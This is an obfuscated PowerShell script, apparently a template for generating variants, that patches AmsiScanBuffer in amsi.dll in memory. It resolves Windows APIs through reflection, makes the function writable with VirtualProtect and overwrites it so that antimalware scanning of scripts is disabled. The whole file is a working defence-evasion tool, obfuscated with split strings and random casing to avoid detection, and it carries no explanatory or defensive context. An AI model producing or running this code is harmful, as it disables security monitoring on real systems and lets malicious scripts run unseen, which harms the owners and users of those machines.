$template_var_name_01 = [aPpDoMain]::CuRrENTdOMaIn;

$template_var_name_26 = [systEM.RUnTimE.iNterOPserViCEs.mArShal];
$template_var_name_33 = [sYsteM.RuntimE.InteRoPSerVICeS.mARshAL]

$template_var_name_02 = $TEMPlAtE_VAr_NAMe_01.gEtasseMBlIes();

$template_var_name_04 = ($template_var_name_02 | ? {$_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals("Sy`st`em.`dl`l") }).GetType(("{4}{0}{2}{6}{5}{1}{8}{7}{3}" -F 'soft.','Nat','Win3' ,'hods','Micro','afe','2.Uns', 'Met','ive') );



function template_var_name_31 {
    Param ($template_var_name_05, $template_var_name_06)
    $template_var_name_07 = $template_var_name_04.GetMethod('GetModuleHandle');
    $template_var_name_07= $template_var_name_07.Invoke($null, @($template_var_name_05));
    $template_var_name_08=@();
    $template_var_name_04.GetMethods() | ForEach-Object {If($_.Name -eq "GetProcAddress") {$template_var_name_08+=$_}};
    $template_var_name_09 = $template_var_name_08[0];
    $template_var_name_10 = $template_var_name_09.Invoke($null, @($template_var_name_07,$template_var_name_06 ));
    return $template_var_name_10;
}



function template_var_name_32 {
    Param (
        [Parameter(Position=0, Mandatory=$True)][Type[]] $template_var_name_11,
        [Parameter(Position=1)][Type] $template_var_name_12 = [Void]
    )
    $template_var_name_13 = $template_var_name_01.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName("Ref"+"le"+"cte"+"dDel"+"egate")), [sYSteM.refLeCtiOn.emIt.ASSeMblyBuILDERaCCEss]::Run);
    $template_var_name_14 = $template_var_name_13.DefineDynamicModule("In"+"Memo"+"ryMo"+"dule", $false);
    $template_var_name_15 = $template_var_name_14.DefineType("MyDelegateType", "Cla"+"ss, Pub"+"lic, Seal"+"ed, AnsiC"+"lass, Aut"+"oCla"+"ss", [sYsTem.MULTIcAsTdeLEgate]);
    $template_var_name_15.DefineConstructor("RTS"+"pecial"+"Nam"+"e, Hid"+"eBy"+"Sig, Pu"+"bli"+"c", [SYSTEM.reFLECtIoN.CALlIngcoNventIoNS]::Standard, $template_var_name_11).SetImplementationFlags("Run"+"time,"+" Man"+"age"+"d");
    $template_var_name_19 = $template_var_name_15.DefineMethod("I"+"nvok"+"e", "Pu"+"blic, Hi"+"deBy"+"Sig, New"+"Slot, Virtual", $template_var_name_12, $template_var_name_11);
    $template_var_name_19.SetImplementationFlags("Run"+"time, Man"+"aged");
    return $template_var_name_15.CreateType();
}

$template_var_name_18 = "Am"+"s"+"i"+"Sca"+"nB"+"uf"+"fe"+"r";

$template_var_name_25 = "ke"+"rnel"+"32."+"dl"+"l";

$template_var_name_30 = "am"+"si."+"d"+"l"+"l";
$template_var_name_20 = template_var_name_31 $template_var_name_30 $template_var_name_18;

$template_var_name_21 = [byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3);

$template_var_name_27 = "Op"+"en"+"P"+"r"+"oce"+"ss";

$template_var_name_28 = "V"+"ir"+"tu"+"alP"+"rot"+"e"+"ct";
$template_var_name_29 = "W"+"ri"+"teP"+"roc"+"ess"+"M"+"e"+"mo"+"ry";

$template_var_name_22 =0;
$template_var_name_23 = 0;
$template_var_name_24 =0;

$hProcess = $template_var_name_26::GetDelegateForFunctionPointer((template_var_name_31 $template_var_name_25 $template_var_name_27), (template_var_name_32 @([UInt32], [UInt32], [UInt32])([IntPtr]))).Invoke(0x001F0FFF, 0, $PID);
$template_var_name_26::GetDelegateForFunctionPointer((template_var_name_31 $template_var_name_25 $template_var_name_28), (template_var_name_32 @([IntPtr], [UIntPtr], [UInt32], [UInt32].MakeByRefType()) ([Bool]))).Invoke($template_var_name_20, [uint32]$template_var_name_21.Length, 4, [ref]$template_var_name_23) | Out-Null;
#$template_var_name_26::GetDelegateForFunctionPointer((template_var_name_31 $template_var_name_25 $template_var_name_29), (template_var_name_32 @([IntPtr], [IntPtr], [Byte[]], [UInt32],[UInt32].MakeByRefType()) ([Bool]))).Invoke($hProcess, $template_var_name_20, $template_var_name_21, [uint32]$template_var_name_21.Length, [ref]$template_var_name_22) | Out-Null;
$template_var_name_33::Copy($template_var_name_21, 0, $template_var_name_20, $template_var_name_21.Length)
#Write-Output "Bytes Written: $template_var_name_22";
$template_var_name_26::GetDelegateForFunctionPointer((template_var_name_31 $template_var_name_25 $template_var_name_28), (template_var_name_32 @([IntPtr], [UIntPtr], [UInt32], [UInt32].MakeByRefType()) ([Bool]))).Invoke($template_var_name_20, [uint32]$template_var_name_21.Length, $template_var_name_23, [ref]$template_var_name_24) | Out-Null;
Write-Output "Done!";
